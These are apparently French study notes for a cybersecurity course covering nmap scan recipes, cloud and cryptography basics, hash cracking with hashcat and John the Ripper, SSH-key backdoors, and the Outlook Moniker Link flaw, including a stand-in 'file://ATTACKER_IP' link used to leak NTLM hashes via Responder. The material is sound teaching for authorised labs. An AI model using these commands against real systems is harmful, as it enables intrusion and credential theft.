| `-F` | Fast : les 100 ports les plus courants (au lieu de 1000) | `nmap -F 10.10.10.10` |
| `-p-` | **Tous** les ports (1 à 65535) | `sudo nmap -p- 10.10.10.10` |
| `-p` | Des ports précis ou une plage | `nmap -p 22,80,443 10.10.10.10` |
| | | `nmap -p 1-1024 10.10.10.10` |
| `--top-ports N` | Les N ports les plus fréquents | `nmap --top-ports 100 10.10.10.10` |

> **Le piège du `-p` :** `-p-` (avec le tiret collé derrière) veut dire "tous les ports". `-p 80` veut dire "le port 80". Ce n'est pas la même option, c'est un tiret qui change tout.
> **SYN vs Connect (question d'entretien) :** le SYN scan est "stealth" car il n'établit jamais la connexion complète, donc l'appli cible ne journalise souvent rien. Le connect scan va au bout du handshake, plus visible.

**3. Détection OS et versions**

| Option | Ce qu'elle fait | Exemple complet |
|---|---|---|
| `-sV` | Détecte la **version** des services (ex : OpenSSH 8.9p1) | `nmap -sV 10.10.10.10` |
| `-O` | Devine le **système d'exploitation** de la cible | `sudo nmap -O 10.10.10.10` |
| `-A` | Tout d'un coup : OS + versions + scripts + traceroute | `sudo nmap -A 10.10.10.10` |
| `-Pn` | Traite la cible comme vivante même si elle ne répond pas au ping | `sudo nmap -Pn -sS 10.10.10.10` |

> **`-sV` est l'option qui rapporte le plus.** Savoir qu'un port 80 est ouvert ne sert pas à grand-chose. Savoir qu'il fait tourner `Apache 2.4.49` te donne une version à chercher dans une base de vulnérabilités. C'est le passage de "un port est ouvert" à "voici une piste d'attaque".
> **Quand utiliser `-Pn` :** quand un scan renvoie "Host seems down" alors que tu sais que la machine existe. Beaucoup de machines bloquent le ping. Sans `-Pn`, Nmap abandonne avant même de scanner.

**4. Timing (vitesse contre discrétion)**

`-T0` à `-T5` : paranoid (0), sneaky (1), polite (2), **normal (3, défaut)**, aggressive (4), insane (5). Plus le chiffre est bas, plus c'est lent et discret, pour ne pas déclencher un IDS.

```
nmap -T4 -F 10.10.10.10
```
En labo ou en CTF, `-T4` est le réglage courant : nettement plus rapide, et la discrétion n'a pas d'importance.

**5. Enregistrer le rapport**

| Option | Format | Exemple complet |
|---|---|---|
| `-oN` | Normal, lisible à l'oeil | `nmap -sV 10.10.10.10 -oN scan.txt` |
| `-oX` | XML (pour d'autres outils) | `nmap -sV 10.10.10.10 -oX scan.xml` |
| `-oG` | Grep-able (pour filtrer avec `grep`) | `nmap -sV 10.10.10.10 -oG scan.gnmap` |
| `-oA` | Les trois d'un coup | `nmap -sV 10.10.10.10 -oA scan` |

> Avec `-oA scan`, tu obtiens `scan.nmap`, `scan.xml` et `scan.gnmap`. **On ne donne pas d'extension**, Nmap les ajoute lui-même.
> **Prends l'habitude de toujours enregistrer.** Un scan complet prend parfois 20 minutes. Le relancer parce qu'on a fermé le terminal est une perte de temps pure.

---

#### Recettes nmap prêtes à copier

> Les commandes réellement utilisées, dans l'ordre où on les lance sur une cible inconnue.

**1. Qui est vivant sur le réseau ?**
```
sudo nmap -sn 10.10.10.0/24
```

**2. Premier coup d'oeil rapide sur une machine**
```
nmap -T4 -F 10.10.10.10
```

**3. Le scan standard, celui qu'on lance 9 fois sur 10**
```
sudo nmap -sS -sV -T4 10.10.10.10 -oN scan_initial.txt
```

**4. Le scan complet, tous les ports (long, à lancer et laisser tourner)**
```
sudo nmap -sS -sV -p- -T4 10.10.10.10 -oA scan_complet
```

**5. Tout, avec détection d'OS et scripts (le plus bruyant)**
```
sudo nmap -A -p- -T4 10.10.10.10 -oA scan_agressif
```

**6. Vérifier des ports précis**
```
nmap -p 22,80,443,445,3389 -sV 10.10.10.10
```

**7. La cible ne répond pas au ping**
```
sudo nmap -Pn -sS -sV 10.10.10.10
```

**8. Les ports UDP courants (le UDP complet est trop lent)**
```
sudo nmap -sU --top-ports 20 10.10.10.10
```

> **La méthode qui fait gagner du temps :** lance la recette 3 pour avoir des résultats en 1 minute et commencer à travailler, et **en parallèle dans un second terminal**, lance la recette 4 qui prendra 20 minutes. Tu ne restes jamais bloqué à attendre.

> **À savoir :** sans `sudo`, Nmap bascule automatiquement du SYN scan (`-sS`) au connect scan (`-sT`), car forger un paquet SYN demande les droits root. Si tes résultats te semblent bizarres, vérifie d'abord si tu as oublié le `sudo`.

> **Rappel légal, non négociable :** scanner une machine sans autorisation écrite est illégal dans la plupart des pays. On ne scanne que les labos (TryHackMe, HackTheBox), ses propres machines, ou une cible couverte par un contrat signé.

---

### Cloud Security Fundamentals

**Modèles de service cloud (qui gère quoi) :**

| Modèle | Ce que le fournisseur gère | Toi tu gères | Exemple |
|---|---|---|---|
| **IaaS** (Infrastructure as a Service) | Matériel, virtualisation, réseau | L'OS et au-dessus | AWS EC2, Azure VM |
| **PaaS** (Platform as a Service) | En plus, l'OS et l'environnement d'exécution | Juste ton application | Heroku, App Engine |
| **SaaS** (Software as a Service) | Tout | Tu utilises juste le logiciel | Gmail, Office 365 |
| **FaaS / Serverless** | Presque tout, tu fournis juste une fonction | Ton bout de code | AWS Lambda |

**Modèles de déploiement :** cloud **public** (partagé, AWS/Azure/GCP), **privé** (dédié à une organisation), **hybride** (mélange). Paiement **à l'usage** (pay-as-you-go).

**Modèle de responsabilité partagée (shared responsibility) :** LE concept clé. Le fournisseur sécurise le cloud (matériel, infrastructure) ; le CLIENT sécurise ce qu'il met DANS le cloud (données, configurations, accès). La plupart des fuites viennent d'une mauvaise config côté client.

**IAM (Identity and Access Management)** : la gestion des identités et des accès.
- **Utilisateurs, groupes, rôles, politiques (policies)** : qui a le droit de faire quoi.
- **Authentification** (prouver qui tu es) vs **autorisation** (ce que tu as le droit de faire).
- **MFA (Multi-Factor Authentication)** : plusieurs preuves d'identité (mot de passe + code).
- **Moindre privilège** : ne donner que les droits strictement nécessaires.

> En cyber : les mauvaises configs IAM (droits trop larges, clés d'accès exposées dans du code) sont un des tout premiers vecteurs d'attaque dans le cloud.

**Stockage cloud et exposition des données :**
- **Object storage** : fichiers stockés dans des **buckets** (AWS S3, Azure Blob, GCP Cloud Storage).
- **Fuite classique** : un bucket laissé en accès **public** = données exposées à tout Internet. Une des premières causes de fuites.
- **Chiffrement** au repos (données stockées) et en transit (données qui circulent).

> En cyber : chercher les buckets mal configurés / publics est une technique d'énumération cloud très courante.

**Cloud networking (réseau cloud) :**
- **VPC (Virtual Private Cloud)** : ton réseau privé isolé dans le cloud.
- **Sous-réseaux (subnets)**, **security groups** (pare-feu au niveau de la machine), **ACL réseau** (au niveau du sous-réseau).
- But : isoler et filtrer le trafic, comme un réseau classique mais virtuel.

**Compute et services de données :**
- **Compute** : la puissance de calcul, sous forme de VMs/instances (EC2), de conteneurs, ou de serverless (fonctions).
- **Services de données** : bases de données managées, files d'attente, API. On y accède via des **API / endpoints** (souvent en HTTPS).

**Environnement "cloud-like" :** un environnement d'entraînement qui imite un vrai cloud, pour pratiquer les concepts sans compte AWS/Azure réel (ce qu'utilise la room).

> **En cyber (pourquoi ça compte) :** le cloud est partout en entreprise, et le pentest cloud est un domaine en pleine expansion. Les points faibles récurrents : IAM mal configuré, buckets de stockage publics, clés d'accès exposées dans du code, security groups trop permissifs. Le modèle de responsabilité partagée explique pourquoi : le fournisseur sécurise l'infra, mais c'est le client qui laisse souvent des portes ouvertes.

---

### Cryptographie (Cryptography Basics)

**Définition (entretien) :** la cryptographie, c'est la pratique des techniques pour **communiquer de façon sûre en présence d'adversaires**. Elle protège trois choses : la **confidentialité** (personne ne lit), l'**intégrité** (personne ne modifie sans être détecté), l'**authenticité** (on parle bien au bon interlocuteur).

**Analogie :** un message chiffré, c'est une lettre enfermée dans un coffre. Le **cipher** est le modèle de coffre (public, tout le monde connaît la marque), la **clé** est la combinaison (secrète). Sans la combinaison, le coffre reste inviolable même en connaissant la marque.

**Le vocabulaire de base (par cœur pour l'entretien)**

| Terme | Définition |
|---|---|
| **Plaintext** | Le message d'origine, lisible (texte, image, fichier...) |
| **Ciphertext** | Le message chiffré, illisible |
| **Cipher** | L'algorithme qui transforme plaintext ↔ ciphertext |
| **Key (clé)** | La suite de bits utilisée pour chiffrer/déchiffrer. Le cipher est public, **la clé est secrète** |
| **Encryption (chiffrement)** | Plaintext → ciphertext, avec un cipher et une clé |
| **Decryption (déchiffrement)** | Ciphertext → plaintext, avec la clé |

> **Piège de vocabulaire :** *encryption* = chiffrer, *decryption* = déchiffrer (avec la clé). "Crypter" est un anglicisme à éviter ; "décrypter" = casser **sans** la clé.

**Les deux grandes familles**

| | Symétrique | Asymétrique |
|---|---|---|
| **Clé** | La **même** pour chiffrer et déchiffrer | Une **paire** : clé **publique** (chiffre) + clé **privée** (déchiffre) |
| **Autre nom** | Cryptographie à clé privée | Cryptographie à clé publique |
| **Force** | Rapide | Résout le problème du partage de clé |
| **Faiblesse** | Comment transmettre la clé secrètement ? | Plus lente, clés plus grandes |
| **Exemples** | DES (obsolète), 3DES (déprécié 2019), **AES** (standard 2001 ; clés 128/192/256 bits) | **RSA** (2048 bits min), Diffie-Hellman, **ECC** (clés plus courtes, sécurité égale) |

> **Pour l'entretien :** ne fais jamais confiance à **DES** (clé 56 bits, cassé en 1999). Le standard symétrique actuel est **AES**. L'asymétrique repose sur des problèmes maths faciles dans un sens, quasi impossibles à inverser.

---

#### Le modulo (%) : le reste d'une division

**Ce que c'est :** ce qui reste quand on a divisé autant de fois que possible sans aller dans les décimales.

**Comment le calculer à la main, en 2 étapes.** Prenons `23 % 6` :
1. Combien de fois 6 tient-il dans 23 ? **3 fois**, car 6 × 3 = 18 (et 6 × 4 = 24, c'est trop)
2. Que reste-t-il ? 23 − 18 = **5**

Donc `23 % 6 = 5`.

**Exemples à refaire à la main pour vérifier :**

| Opération | Raisonnement | Résultat |
|---|---|---|
| `10 % 3` | 3 tient 3 fois (9), reste 1 | **1** |
| `17 % 5` | 5 tient 3 fois (15), reste 2 | **2** |
| `100 % 7` | 7 tient 14 fois (98), reste 2 | **2** |
| `7 % 7` | 7 tient 1 fois (7), reste 0 | **0** |
| `5 % 10` | 10 tient **0** fois, il reste tout | **5** |
| `23 % 6` | 6 tient 3 fois (18), reste 5 | **5** |

> **Le cas qui surprend :** quand le premier nombre est **plus petit** que le second (`5 % 10`), le résultat est le nombre lui-même. Rien n'a pu être retiré.

**Deux propriétés à retenir**
- **Le résultat est toujours entre 0 et n−1.** `x % 26` donne forcément un nombre de 0 à 25. `x % 2` donne 0 ou 1. C'est ce qui permet de "boucler" dans un intervalle fixe
- **L'opération n'est pas réversible.** Si `x % 5 = 4`, alors x peut être 4, 9, 14, 19, 24... une infinité de possibilités. **On ne peut pas remonter.** C'est exactement pour ça que la crypto l'utilise partout

**L'analogie de l'horloge.** Une horloge est un modulo 12. Il est 15h ? `15 % 12 = 3`, l'aiguille est sur le 3. Quand on dépasse 12, on repart à zéro. Le modulo fait pareil avec n'importe quel nombre.

**Où on le croise en cyber**
- **RSA et Diffie-Hellman** : toute la sécurité repose sur l'impossibilité pratique de remonter une exponentiation modulaire
- **Chiffrement de César** : `% 26` pour revenir au début de l'alphabet après Z
- **Savoir si un nombre est pair** : `n % 2 == 0`
- **Répartir des éléments dans des cases** : `index % nombre_de_cases`

**En Python :** l'opérateur est `%`, comme en maths.
```python
print(23 % 6)     # 5
print(5 % 10)     # 5
print(10 % 2 == 0)  # True, donc 10 est pair
```

---

#### XOR (⊕) : le OU exclusif

**La règle en une phrase :** le résultat est **1 si les deux bits sont différents**, **0 s'ils sont identiques**.

| A | B | A ⊕ B |
|---|---|---|
| 0 | 0 | **0** |
| 0 | 1 | **1** |
| 1 | 0 | **1** |
| 1 | 1 | **0** |

**Exemple sur 4 bits.** On aligne et on compare colonne par colonne :

```
  1 0 1 0
⊕ 1 1 0 0
---------
  0 1 1 0
```
Colonne 1 : 1 et 1 identiques → 0. Colonne 2 : 0 et 1 différents → 1. Colonne 3 : 1 et 0 différents → 1. Colonne 4 : 0 et 0 identiques → 0.

**Les deux propriétés qui font tout**
- `A ⊕ A = 0` : un nombre XOR lui-même s'annule
- `A ⊕ 0 = A` : XOR avec zéro ne change rien

C'est de là que vient le chiffrement : `C = P ⊕ K` (chiffrer), puis `C ⊕ K = P ⊕ K ⊕ K = P ⊕ 0 = P` (déchiffrer). **La même opération chiffre et déchiffre.**

**Exemple complet, chiffrer la lettre A avec la clé K**

1. Convertir en binaire (via le code ASCII) :
   - `A` = 65 = `0100 0001`
   - `K` = 75 = `0100 1011`

2. Chiffrer :
```
  0100 0001     (A, le plaintext)
⊕ 0100 1011     (K, la clé)
-------------
  0000 1010     (le ciphertext, valeur 10)
```

3. Déchiffrer, en refaisant exactement la même opération avec la même clé :
```
  0000 1010     (le ciphertext)
⊕ 0100 1011     (K, la clé)
-------------
  0100 0001     (65 = A, on est revenu au plaintext)
```

**Pourquoi XOR seul ne suffit pas.** C'est incassable **uniquement** si la clé est aussi longue que le message, aléatoire, et utilisée **une seule fois** (c'est le **one-time pad**, le seul chiffrement mathématiquement prouvé inviolable). Dès qu'on réutilise une clé courte en boucle, ça se casse :
- **Known plaintext :** si on connaît un bout du message clair, `P ⊕ C = K` donne directement la clé
- **Réutilisation de clé :** deux messages chiffrés avec la même clé, `C1 ⊕ C2 = P1 ⊕ P2`, la clé disparaît et l'analyse statistique fait le reste

**En Python :** l'opérateur est `^`.
```python
print(1010 ^ 1100)   # attention, ceci est en DECIMAL, pas en binaire
print(0b1010 ^ 0b1100)  # 6, soit 0110 en binaire. Le prefixe 0b indique du binaire
print(65 ^ 75)       # 10
print(10 ^ 75)       # 65, on revient a la valeur de depart
```

> **Piège Python déjà croisé :** `^` c'est XOR, **ce n'est pas la puissance**. Pour élever à une puissance c'est `**`. `5 ^ 2` donne `7` et non `25`, sans aucun message d'erreur.

---

#### Chiffrement de César

**Le principe :** décaler chaque lettre de l'alphabet d'un nombre fixe de positions. Ce nombre est la clé.

**Exemple, décalage de 3 :**

```
Alphabet :  A B C D E F G ... W X Y Z
Décalé  :  D E F G H I J ... Z A B C
```

Le mot `HELLO` devient `KHOOR` :

| Lettre | Position | +3 | Nouvelle lettre |
|---|---|---|---|
| H | 7 | 10 | **K** |
| E | 4 | 7 | **H** |
| L | 11 | 14 | **O** |
| L | 11 | 14 | **O** |
| O | 14 | 17 | **R** |

**Où le modulo intervient.** Que faire quand on dépasse Z ? On revient au début, et c'est exactement le rôle du `% 26` :

- `X` est en position 23. 23 + 3 = **26**. Or 26 n'existe pas, l'alphabet s'arrête à 25
- `26 % 26 = 0`, et la position 0 est **A**. Donc `X` devient `A`

**Les formules (avec A = 0, B = 1, ... Z = 25) :**
- Chiffrer : `C = (P + clé) % 26`
- Déchiffrer : `P = (C − clé) % 26`

**ROT13, le cas particulier.** Un César avec une clé de 13. Comme 13 + 13 = 26, appliquer ROT13 **deux fois** ramène au message d'origine. La même opération chiffre et déchiffre, comme pour XOR.

**Pourquoi c'est cassé depuis longtemps**
- **Il n'y a que 25 clés possibles.** Un ordinateur les teste toutes instantanément, un humain en quelques minutes. C'est du **brute-force** trivial
- **Analyse de fréquence :** en français comme en anglais, la lettre la plus fréquente est le E. Si dans le texte chiffré c'est le H qui domine, la clé est probablement 3. Aucun brute-force nécessaire
- Il ne masque pas la structure : longueur des mots, lettres répétées, tout reste visible

> **En cyber :** aucune valeur défensive, mais on le croise **constamment en CTF** et dans les challenges d'introduction. Le réflexe : voir un texte qui ressemble à du langage avec des lettres décalées, tester ROT13 puis les 25 décalages. **CyberChef** (outil web) le fait en un clic avec l'opération "ROT13" ou "Caesar Box".

---

> **Alice et Bob** : les deux personnages fictifs qui veulent communiquer en sécurité dans tous les exemples de crypto.

---

### Cryptographie à clé publique (Public Key Cryptography Basics)

**L'idée en une phrase :** l'asymétrique sert surtout à **échanger en sécurité une clé symétrique**, parce que le symétrique est rapide mais on ne sait pas comment se transmettre la clé sans se faire écouter.

**L'analogie du cadenas (à retenir absolument) :** tu veux envoyer un secret à un ami sans que personne ne le lise. Tu lui demandes un **cadenas ouvert** (sa clé publique), lui seul a la **clé du cadenas** (sa clé privée). Tu mets ton message dans une boîte, tu la fermes avec son cadenas, tu l'envoies. Même si on intercepte la boîte, personne ne peut l'ouvrir sauf lui. → cadenas = clé publique, clé du cadenas = clé privée.

**RSA** (le grand classique)
- Repose sur un problème mathématique simple dans un sens, quasi impossible dans l'autre : **multiplier deux grands nombres premiers est facile, retrouver les deux facteurs d'un énorme nombre est infaisable**.
- Les variables à connaître pour les CTF : `p` et `q` (deux grands nombres premiers), `n` (leur produit), `e` (exposant public), `d` (exposant privé), `m` (message clair), `c` (message chiffré). **Clé publique = (n, e)**, **clé privée = (n, d)**.
- En CTF crypto, on te donne souvent quelques-unes de ces valeurs et tu dois casser le chiffrement. Outils : **RsaCtfTool**, **rsatool**.

**Diffie-Hellman (DH)** : échange de clé
- But : **se mettre d'accord sur un secret commun à travers un canal public**, sans jamais transmettre ce secret.
- Analogie des peintures : chacun garde une couleur secrète, on mélange avec une couleur publique commune, on s'échange les mélanges, puis on rajoute sa couleur secrète. Les deux arrivent à la même couleur finale, qu'un espion ne peut pas reconstituer.
- Souvent utilisé **avec** RSA : DH pour l'accord de clé, RSA pour les signatures et l'authentification (empêche l'attaque **man-in-the-middle**).

**SSH et les clés (très pratique en pentest)**

| Élément | À retenir |
|---|---|
| `ssh-keygen -t ed25519` | Générer une paire de clés (types : rsa, ecdsa, ed25519...) |
| `id_ed25519` (ou `id_rsa`) | La clé **privée** : JAMAIS la partager, comme un mot de passe |
| `id_ed25519.pub` | La clé **publique** : à copier sur le serveur |
| `~/.ssh/authorized_keys` | Le fichier du serveur qui liste les clés publiques autorisées |
| `ssh -i cle_privee user@host` | Se connecter en fournissant une clé privée précise |
| Permissions `600` sur la clé privée | Obligatoire, sinon SSH refuse la clé |

> **En cyber (à connaître) :** trouver une clé privée SSH sur une machine = souvent un accès direct. Laisser sa propre clé publique dans `authorized_keys` = une **backdoor** discrète. Et une clé privée protégée par passphrase se **casse** avec John (`ssh2john` puis John). Une clé SSH est aussi un excellent moyen d'**upgrader un reverse shell** instable en vrai shell.

**Signatures numériques et certificats**
- **Signature numérique :** on signe avec sa **clé privée**, tout le monde vérifie avec la **clé publique**. Ça prouve l'**authenticité** (c'est bien toi) et l'**intégrité** (le fichier n'a pas changé). En pratique on signe le **hash** du document, pas le document entier.
- **Certificat :** c'est ce qui prouve l'identité d'un serveur HTTPS. Chaîne de confiance : le certificat est signé par une organisation, validée par une **CA (Certificate Authority)**, elle-même déjà approuvée par ton navigateur/OS → ton navigateur fait confiance au site.
- **Let's Encrypt** : pour obtenir un certificat TLS **gratuit** pour son propre domaine.

**PGP / GPG**
- **PGP** (Pretty Good Privacy) : logiciel de chiffrement de fichiers et d'emails. **GPG (GnuPG)** en est la version open source (standard OpenPGP).
- `gpg --full-gen-key` : générer sa paire de clés. `gpg --import backup.key` : importer une clé. `gpg --decrypt message.gpg` : déchiffrer.
- En CTF : une clé GPG protégée par passphrase se casse avec **gpg2john** + John.

> **Vocabulaire de fin de room :** **cryptanalyse** = l'étude des méthodes pour casser la crypto sans la clé. **Attaque par brute-force** = tester toutes les clés/mots de passe possibles. **Attaque par dictionnaire** = tester une liste de mots probables (bien plus efficace quand le mot de passe est un mot courant).

---

### Hachage (Hashing Basics)

**Définition (entretien) :** une fonction de hachage prend une entrée de **n'importe quelle taille** et produit une empreinte de **taille fixe** (le *hash* / *digest*). C'est à **sens unique** : impossible (infaisable) de remonter de l'empreinte à l'entrée.

**Analogie :** le hash est le **smoothie** d'un fruit. Facile de mixer un fruit en smoothie (calculer le hash), impossible de reconstituer le fruit d'origine à partir du smoothie (inverser). Et changer un seul ingrédient donne un smoothie de couleur totalement différente.

**Hash ≠ chiffrement ≠ encodage (piège d'entretien classique) :**

| | Réversible ? | Clé ? | But |
|---|---|---|---|
| **Hachage** | NON (sens unique) | Non | Intégrité, stockage de mots de passe |
| **Chiffrement** | Oui, avec la clé | Oui | Confidentialité |
| **Encodage** (base64...) | Oui, par tous | Non | Compatibilité, transport. **Aucune sécurité** |

**Propriété clé :** le moindre bit changé dans l'entrée change **radicalement** le hash (effet avalanche). Les fichiers `T` et `U` diffèrent d'un seul bit → hashes totalement différents.

**Collision :** deux entrées différentes qui donnent le **même** hash. Inévitable en théorie (**principe des tiroirs** : plus d'entrées possibles que de sorties), mais une bonne fonction rend ça **négligeable**. **MD5 et SHA-1 sont cassés** (on sait fabriquer des collisions), à ne plus utiliser pour la sécurité.

**Algorithmes et tailles de sortie :**

| Algo | Sortie | Statut |
|---|---|---|
| **MD5** | 16 octets (128 bits) | Cassé, à éviter |
| **SHA-1** | 20 octets (160 bits) | Cassé, à éviter |
| **SHA-256** | 32 octets (256 bits) | OK |
| **SHA-512** | 64 octets | OK |

> Rappel : le nombre de valeurs possibles = 2^(nombre de bits). 4 bits → 2^4 = 16 valeurs.

**Stockage des mots de passe (le cœur du sujet)**
- On ne stocke **jamais** un mot de passe en clair. On stocke son **hash**. À la connexion, on hache ce que tu tapes et on compare.
- **Rainbow table :** une table géante hash → mot de passe, pour retrouver un mot de passe instantanément. C'est pourquoi (CrackStation, Hashes.com fonctionnent ainsi).
- **Salt (sel) :** une valeur aléatoire **unique par utilisateur**, ajoutée au mot de passe avant hachage. Résultat : deux utilisateurs avec le même mot de passe ont des hashes différents, et les rainbow tables deviennent inutiles. Le salt n'a pas besoin d'être secret.
- **Bonnes fonctions pour les mots de passe :** **Bcrypt, Scrypt, Argon2, PBKDF2** (lentes exprès, et gèrent le salt automatiquement).

**Reconnaître un hash Linux :** dans `/etc/shadow`, format `$prefix$options$salt$hash`. Le préfixe donne l'algo :

| Préfixe | Algo |
|---|---|
| `$y$` | yescrypt (moderne, recommandé) |
| `$6$` | sha512crypt |
| `$2b$/$2y$/$2a$` | bcrypt |
| `$1$` | md5crypt (faible) |

> Windows stocke ses hashes dans la **SAM**, au format **NTLM** (variante de MD4, visuellement identique à MD5 → le contexte fait la différence). Outil d'extraction : **mimikatz**.

**Casser un hash (offensive)**

On ne "déchiffre" pas un hash (c'est irréversible). On le **casse** : on hache des millions de candidats et on compare jusqu'à trouver le même.

**Hashcat** (utilise le GPU, très rapide) :
```
hashcat -m <type> -a 0 hash.txt /usr/share/wordlists/rockyou.txt
```
- `-m` = type de hash (ex : `0` = MD5, `1000` = NTLM, `3200` = bcrypt, `1400` = SHA-256). La page "Hashcat example hashes" liste tous les codes
- `-a 0` = mode straight (un mot après l'autre depuis la wordlist)

**John the Ripper** (utilise le CPU, marche partout) :
```
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```
- Les outils `*2john` extraient un hash crackable depuis un fichier : `ssh2john id_rsa > hash`, `gpg2john`, `zip2john`...
- `rockyou.txt` (dans `/usr/share/wordlists`) : la wordlist mythique, 14 millions de mots de passe issus d'une vraie fuite.

> **Piège :** cracker un hash sur une VM est lent (pas d'accès au GPU). Pour hashcat, lance-le sur ta **machine hôte** pour profiter du GPU.

**HMAC :** un hash **avec une clé secrète**, qui prouve à la fois l'**intégrité** (le message n'a pas changé) ET l'**authenticité** (l'expéditeur connaît la clé). Formule : `HMAC(K,M) = H((K⊕opad) || H((K⊕ipad) || M))`.

**Encodage (à ne pas confondre) :** transformer des données pour les rendre compatibles/transportables. `base64` est le plus courant :
```
echo -n "TryHackMe" | base64        # encoder → VHJ5SGFja01l
echo "VHJ5SGFja01l" | base64 -d     # décoder → TryHackMe
```
Réversible par tout le monde, aucune sécurité. Autres : base32, ASCII, UTF-8/16/32.

---

### John the Ripper (crackage de hash)

**Définition (entretien) :** John the Ripper (ou "John") est un outil de **crackage de mots de passe** par attaque dictionnaire et force brute, compatible avec une énorme variété de types de hash. La version étendue **"Jumbo John"** ajoute les outils de conversion (`zip2john`, `rar2john`, `ssh2john`...), c'est celle qu'on utilise.

**Analogie du blender :** un hash, c'est un smoothie. Facile de mixer des fruits (hacher un mot), impossible de reconstituer les fruits depuis le smoothie (inverser le hash). John ne reconstitue rien : il prend des millions de mots connus, les mixe un par un, et compare chaque smoothie obtenu au smoothie cible. Quand ça correspond, il tient le mot.

**LE point à ne jamais confondre (question piège d'entretien) :**

| | Chiffrement | Hachage |
|---|---|---|
| Réversible ? | **Oui**, avec la clé (déchiffrement) | **Non**, jamais (sens unique) |
| Exemple | HTTPS/TLS (Wireshark sans la clé = illisible) | Mot de passe dans /etc/shadow |

John **ne "déchiffre" pas** un hash (impossible). Il le **casse** : il teste des candidats dans le sens normal jusqu'à retomber sur le même hash. "Décrypter un hash" est un abus de langage. Côté maths : hacher est un problème **facile (P)**, inverser un hash est **infaisable (NP)**.

#### Syntaxe et modes de base

`john [options] [fichier_de_hash]`

| Commande | Ce qu'elle fait |
|---|---|
| `john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt` | Attaque par dictionnaire (le mode le plus courant). John devine le format seul |
| `john --format=raw-md5 --wordlist=... hash.txt` | Force un **format précis** (plus fiable que la détection auto) |
| `john --single --format=... hash.txt` | **Single Crack** : dérive des mots de passe du nom d'utilisateur (word mangling). Fichier au format `user:hash` |
| `john --show hash.txt` | **Affiche** un mot de passe déjà cassé (lit l'historique `~/.john/john.pot`) |

> **rockyou.txt** : la wordlist de référence, issue du piratage de rockyou.com en 2009. Chemin : `/usr/share/wordlists/rockyou.txt`.
> **Préfixe `raw-` :** pour un hash standard, il faut souvent `raw-md5`, `raw-sha1`, `raw-sha256`, `raw-sha512`. Pour trouver le bon nom : `john --list=formats | grep -i "md5"`.

#### Le piège de `--show` (rencontré en pratique)

`john --show` **ne casse rien**, il LIT juste l'historique `john.pot`. Lancé avant le crack, il affiche `0 password hashes cracked`. La bonne séquence en 2 temps :
1. **Casser** : `john --wordlist=rockyou.txt hash.txt` (John affiche le mot de passe et l'enregistre dans john.pot)
2. **Revoir** : `john --show hash.txt`

> Si tu relances l'attaque sur un hash déjà cassé, John dit `No password hashes left to crack` : il l'a en mémoire (john.pot), utilise `--show`. Rien de cassé, c'est juste sa mémoire.

#### Identifier un hash inconnu

| Longueur (hex) | Type probable |
|---|---|
| 32 | MD5, MD4, **ou NTLM** |
| 40 | SHA-1 |
| 64 | SHA-256 |
| 128 | SHA-512 |

Outils : **hash-identifier** (`python3 hash-id.py`) ou **nth** (Name That Hash). Si un hash de 32 échoue en `raw-md5`, tester `NT` (NTLM) ou `raw-md4`.

#### Cas d'usage à connaître

**Windows (NTLM) :** format `NT`.
```
john --format=NT --wordlist=rockyou.txt ntlm.txt
```
Les hash NTLM se récupèrent dans la base SAM ou NTDS.dit (via Mimikatz).

**Linux (/etc/shadow) :** combiner d'abord `/etc/passwd` et `/etc/shadow` avec `unshadow` :
```
unshadow passwd.txt shadow.txt > unshadowed.txt
john --format=sha512crypt --wordlist=rockyou.txt unshadowed.txt
```
> **sha512crypt (`$6$`) ≠ raw-sha512.** Le `sha512crypt` de /etc/shadow (commence par `$6$`) a un **sel** et fait **5000 itérations**, donc LENT à cracker. Le `raw-sha512` (empreinte de fichier) est sans sel, 1 tour, rapide. Sur hashes.com, "SHA512 (Unix)" = sha512crypt, c'est le même. Distinction classique d'entretien.

**Custom rules :** définies dans `john.conf`. Exploitent la prévisibilité des mots de passe "complexes" (ex : `Polopassword1!`). Modifiers : `Az` (ajoute à la fin), `A0` (au début), `c` (majuscule). Appel : `--rule=NomRegle`.

#### Le pattern universel `X2john` (le plus important)

Pour cracker un fichier protégé, John le **convertit en hash**, puis on crack ce hash normalement. Toujours le même schéma :
```
<outil>2john le_fichier > hash.txt
john --wordlist=rockyou.txt hash.txt
```

| Outil | Pour cracker |
|---|---|
| `zip2john fichier.zip > hash.txt` | Un ZIP protégé par mot de passe |
| `rar2john fichier.rar > hash.txt` | Une archive RAR |
| `ssh2john id_rsa > hash.txt` | La passphrase d'une clé privée SSH |

> Si `ssh2john` n'est pas trouvé : `python3 /opt/john/ssh2john.py id_rsa > hash.txt`.

> **En cyber :** après une intrusion, on dump les hash (SAM, /etc/shadow) et on les crack **hors ligne** pour récupérer des mots de passe, souvent réutilisés ailleurs (mouvement latéral). Un `id_rsa` ou une archive protégée trouvés sur une cible se cassent avec John.

---

### Exploitation Basics (module 7)

#### Moniker Link (CVE-2024-21413)

**Définition (entretien) :** vulnérabilité **Microsoft Outlook** (février 2024, CVSS **9.8, Critique**) qui provoque une **fuite d'identifiants** (et théoriquement une RCE). En envoyant un email piégé, l'attaquant force Outlook à envoyer le **hash netNTLMv2** de la victime quand elle clique sur un lien.

**Comment ça marche, en 3 idées :**
1. Outlook a une protection, le **"Protected View"**, qui ouvre en lecture seule et bloque le contenu actif (liens, macros) des emails non fiables.
2. Un **Moniker Link** pointe vers une ressource via un protocole comme `file://`. Un `file://ATTACKER_IP/partage` force Outlook à s'authentifier en **SMB** vers l'attaquant, ce qui envoie le hash de la victime.
3. La faille : ajouter le caractère spécial **`!`** dans le lien (`file://ATTACKER_IP/test!exploit`) **contourne le Protected View**. Le partage n'a même pas besoin d'exister, l'authentification part quand même.

**L'attaque, côté attaquant :**
1. Lancer un **listener** qui capture les hash : `responder -I ens5` (Responder écoute et récupère le hash).
2. Envoyer à la victime un email contenant le Moniker Link piégé (via un PoC Python + serveur SMTP).
3. La victime clique. Son **hash netNTLMv2** apparaît dans Responder.
4. Ce hash se casse ensuite avec John/Hashcat (format `netntlmv2`), ou se rejoue (attaque **relay**).

**Vocabulaire clé :**
- **netNTLMv2** : le hash d'authentification **réseau** Windows (challenge-réponse). Différent du NTHash stocké. C'est lui qui fuite ici.
- **Responder** : outil qui répond aux requêtes LLMNR / NBT-NS / SMB et capture les hash d'authentification. Un classique du pentest interne Active Directory.
- **Protected View** : le mode lecture seule d'Outlook qui bloque le contenu actif.

**Le côté défensif (détection et remédiation) :**
